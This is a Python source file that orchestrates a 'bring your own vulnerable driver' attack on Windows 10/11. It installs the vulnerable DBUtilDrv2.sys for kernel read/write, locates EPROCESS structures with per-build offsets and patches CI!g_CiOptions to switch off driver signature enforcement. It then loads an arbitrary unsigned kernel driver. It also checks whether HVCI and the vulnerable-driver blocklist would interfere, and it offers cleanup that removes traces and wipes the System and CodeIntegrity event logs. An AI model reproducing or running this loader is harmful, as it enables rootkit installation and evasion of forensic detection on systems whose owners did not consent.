"""Loader orchestration: HVCI check -> DBUtilDrv2 -> DSE patch -> service load -> cleanup."""

from __future__ import annotations

import argparse
import ctypes
import os
import sys
import time
from typing import Optional

from byovd import (DBUtil, KernelRW, cleanup_all, dse_patch, dse_restore,
                   service_install, service_start, service_stop,
                   service_uninstall, winapi)

# EPROCESS offsets per Windows build (UniqueProcessId, ActiveProcessLinks,
# SignatureLevel region start). Values from dellicious + public tables.
_OFFSETS = {
    10240: (0x2E8, 0x2F0),
    10586: (0x2E8, 0x2F0),
    14393: (0x2E8, 0x2F0),
    15063: (0x2E8, 0x2F0),
    16299: (0x2E8, 0x2F0),
    17134: (0x2E8, 0x2F0),
    17763: (0x2E0, 0x2E8),
    18362: (0x2E8, 0x2F0),
    18363: (0x2E8, 0x2F0),
    19041: (0x440, 0x448),
    19042: (0x440, 0x448),
    19043: (0x440, 0x448),
    19044: (0x440, 0x448),
    19045: (0x440, 0x448),
    22000: (0x440, 0x448),   # Win11 21H2
    22621: (0x440, 0x448),   # Win11 22H2 / 23H2
    26100: (0x1E0, 0x1E8),   # Win11 24H2 (offsets shifted; verify on target!)
    26200: (0x1E0, 0x1E8),   # Win11 25H2+ dev builds (unverified - verify!)
}


def hvci_enabled() -> bool:
    """Query Memory Integrity (HVCI) state via the WAF registry mirror."""
    try:
        k = ctypes.c_void_p()
        adv = ctypes.WinDLL("advapi32")
        # HKLM\SYSTEM\CurrentControlSet\Control\DeviceGuard\Scenarios\Hvci
        # EnableErrorValues: 1 = running
        import winreg
        path = r"SYSTEM\CurrentControlSet\Control\DeviceGuard\Scenarios\Hvci"
        with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, path) as key:
            val, typ = winreg.QueryValueEx(key, "EnableErrorValues")
            return val in (1, 2)
    except (FileNotFoundError, OSError):
        return False


def vulnerable_driver_blocklist_enabled() -> bool:
    try:
        import winreg
        path = r"SYSTEM\CurrentControlSet\Control\CI\Config"
        with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, path) as key:
            val, _ = winreg.QueryValueEx(key, "VulnerableDriverBlocklistEnable")
            return bool(val)
    except (FileNotFoundError, OSError):
        return False  # default-on on Win11; absence usually means not configured


def warn_environment() -> None:
    hvci = hvci_enabled()
    blocklist = vulnerable_driver_blocklist_enabled()
    print(f"[*] HVCI (Memory Integrity): {'ENABLED' if hvci else 'disabled'}")
    print(f"[*] Vulnerable driver blocklist: "
          f"{'enabled' if blocklist else 'not configured / disabled'}")
    if blocklist:
        print("[!] Blocklist is enabled. DBUtilDrv2.sys is currently NOT on it, "
              "but Microsoft ships updates - re-verify before each use.")
    if not hvci:
        print("[i] HVCI disabled: DBUtilDrv2 will load without restrictions.")


def load_driver(sys_path: str, service_name: str,
                dbutil_sys: str, dbutil_inf: str,
                skip_dse: bool = False, clear_eventlog: bool = False) -> int:
    sys_path = os.path.abspath(sys_path)
    if not os.path.isfile(sys_path):
        print(f"[-] target driver not found: {sys_path}")
        return 1

    warn_environment()

    print(f"[*] target driver: {sys_path}")
    print(f"[*] exploit driver: {dbutil_sys}")

    db = DBUtil(dbutil_sys, dbutil_inf)
    digest = db.verify_hash()
    print(f"[+] DBUtilDrv2.sys hash verified: {digest[:16]}...")

    dse = None
    try:
        db.install()
        print("[+] DBUtilDrv2 installed")
        db.open()
        print(f"[+] device handle: {db.DEVICE_PATH}")

        rw = KernelRW(db)

        build = winapi.windows_build()
        if build not in _OFFSETS:
            print(f"[-] no EPROCESS offsets for build {build} - aborting")
            return 2
        pid_off, links_off = _OFFSETS[build]
        print(f"[*] Windows build {build}: UniqueProcessId={pid_off:#x} "
              f"ActiveProcessLinks={links_off:#x}")

        system_eproc = rw.ps_initial_system_process()
        print(f"[+] nt!PsInitialSystemProcess EPROCESS: {system_eproc:#x}")

        # Sanity check the walk with the System process itself (PID 4)
        check = rw.find_eprocess(4, pid_off, links_off)
        if check != system_eproc:
            print(f"[!] EPROCESS walk sanity check mismatch "
                  f"({check:#x} vs {system_eproc:#x}) - offsets may be wrong")
        else:
            print("[+] EPROCESS walk sanity check OK")

        if not skip_dse:
            print("[*] patching DSE (CI!g_CiOptions = 0) ...")
            dse = dse_patch(rw)
            print("[+] DSE patched")

        print(f"[*] installing target driver service '{service_name}' ...")
        service_install(service_name, sys_path)
        service_start(service_name)
        print(f"[+] driver '{service_name}' loaded")

        if dse is not None:
            dse_restore(dse)
            dse = None
            print("[+] DSE restored")

        print("[*] unloading exploit driver ...")
    finally:
        try:
            db.close()
            db.remove()
            print("[+] DBUtilDrv2 removed")
        except Exception as e:  # noqa: BLE001
            print(f"[!] DBUtil removal incomplete: {e}")

    print(f"[*] cleaning traces ...")
    report = cleanup_all(service_name, clear_eventlog=clear_eventlog)
    for k, v in report.items():
        print(f"    {k}: {v}")
    print("[!] Clean exit")
    return 0


def unload_driver(service_name: str, clear_eventlog: bool = False) -> int:
    try:
        service_stop(service_name)
    except OSError:
        pass
    try:
        service_uninstall(service_name)
        print(f"[+] service '{service_name}' removed")
    except OSError as e:
        print(f"[!] service removal failed: {e}")
    report = cleanup_all(service_name, clear_eventlog=clear_eventlog)
    for k, v in report.items():
        print(f"    {k}: {v}")
    return 0


def main() -> int:
    ap = argparse.ArgumentParser(
        prog="byovd-loader",
        description="Load an unsigned kernel driver on Win10/11 (HVCI-aware) "
                    "via DBUtilDrv2.sys kernel R/W, then clean all traces.")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p_load = sub.add_parser("load", help="load a driver")
    p_load.add_argument("driver", help="path to the .sys to load")
    p_load.add_argument("-n", "--name", default="DrvMapTarget",
                        help="service name for the target driver")
    p_load.add_argument("--dbutil-sys", required=True,
                        help="path to DBUtilDrv2.sys")
    p_load.add_argument("--dbutil-inf", help="path to DBUtilDrv2.inf "
                                             "(default: alongside the .sys)")
    p_load.add_argument("--skip-dse", action="store_true",
                        help="do not patch driver signature enforcement")
    p_load.add_argument("--clear-eventlog", action="store_true",
                        help="wipe System + CodeIntegrity event logs after load")

    p_unload = sub.add_parser("unload", help="stop + remove a loaded driver")
    p_unload.add_argument("-n", "--name", required=True)
    p_unload.add_argument("--clear-eventlog", action="store_true")

    args = ap.parse_args()
    if args.cmd == "load":
        return load_driver(args.driver, args.name, args.dbutil_sys,
                           args.dbutil_inf or
                           os.path.splitext(args.dbutil_sys)[0] + ".inf",
                           skip_dse=args.skip_dse,
                           clear_eventlog=args.clear_eventlog)
    return unload_driver(args.name, clear_eventlog=args.clear_eventlog)


if __name__ == "__main__":
    sys.exit(main())
